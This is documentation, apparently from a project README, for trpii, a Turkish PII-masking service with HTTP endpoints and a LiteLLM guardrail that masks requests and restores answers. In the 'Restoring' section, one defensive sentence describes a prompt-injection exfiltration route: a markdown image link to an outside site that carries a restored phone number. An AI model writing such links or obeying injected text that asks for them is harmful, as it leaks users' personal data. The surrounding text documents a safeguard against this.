# Integrations

[Türkçe](integrations.tr.md)

## HTTP service

```bash
pip install "trpii[onnx,server] @ git+https://github.com/haticebaydemir/trpii"
trpii serve --model models/berturk-v5-s42-int8
```

| request | send | get |
|---|---|---|
| `POST /v1/mask` | `text`, optional `session_id` | `session_id`, `masked`, `entities` |
| `POST /v1/restore` | `session_id`, `text` | `text` |
| `POST /v1/audit` | `session_id`, `text` | `clean`, `leaked`, `new` |
| `POST /v1/forget` | `session_id` | `forgotten` |
| `GET /health` | | `status`, `version`, `model` |

```bash
curl -s localhost:8080/v1/mask -H "Content-Type: application/json" \
  -d '{"text": "Ben Ahmet Yılmaz, numaram 0532 123 45 67"}'
```

Send the `session_id` you got with the next message of the same conversation, and the same person gets the
same placeholder.

- By default only this computer can reach the service. To open it, you must set `TRPII_API_KEY`; requests
  then need the header `Authorization: Bearer <key>`. Put a reverse proxy with TLS in front of it.
- Real values stay in memory. A session that is not used for 30 minutes is deleted. After a restart all
  sessions are gone. Several worker processes do not share sessions.
- Requests are not logged, and error messages do not repeat the text.

## LiteLLM

Masks the request to the LLM provider and restores the answer on its way back.

```yaml
# config.yaml
guardrails:
  - guardrail_name: trpii
    litellm_params:
      guardrail: trpii.integrations.litellm.TrpiiGuardrail
      mode: [pre_call, post_call]
      default_on: true
      model_path: models/berturk-v5-s42-int8
      terms: ["Proje Atlas"]
      # optional: labels, allow, terms, speech, instructions, links, restore_tools
```

**What is masked**

- Every text field of a message: system messages, tool calls, reasoning, documents and fields that trpii
  does not know. Only ids, type names and links stay open.
- Organisations in the system message too. Use `allow` to leave out your own company.
- Numbers split over messages: "Numaram 0532" / "123" / "45 67". LiteLLM sends the whole conversation each
  time, so the first piece is hidden as well. In the HTTP service and with `Session.mask`, messages come one
  by one: the pieces are hidden from the start if somebody asked for the number or announced it ("TC'm 123"),
  otherwise only once the number is complete.

**What is not**

- Images, audio files and the content of links.
- The `user` field of the request and the tool definitions (`tools`). LiteLLM uses `user` to count usage; do
  not put an e-mail address there.

**If something goes wrong**, a request that cannot be masked is not sent. LiteLLM's logs hold the text with
placeholders, not the real values.

**Restoring**

- Works for the OpenAI chat and text completion formats, also when the answer is streamed. With the
  Responses API and the Anthropic format the request is masked, but the answer comes back with placeholders.
- Real values are not written into links to unknown sites. A hostile text could otherwise make the LLM write
  `![](https://site/?q=[TELEFON_1])` and send the number away. Links the user wrote, `tel:` and `mailto:` are
  restored. Allow your own site with `links: ["firma.com.tr"]`.
- Tool calls get the real values by default. If one of your tools sends data out, such as a web search, name
  the tools that may see them: `restore_tools: ["randevu_olustur"]`. `restore_tools: false` allows none.

Tried on a real proxy with LiteLLM 1.115.1.
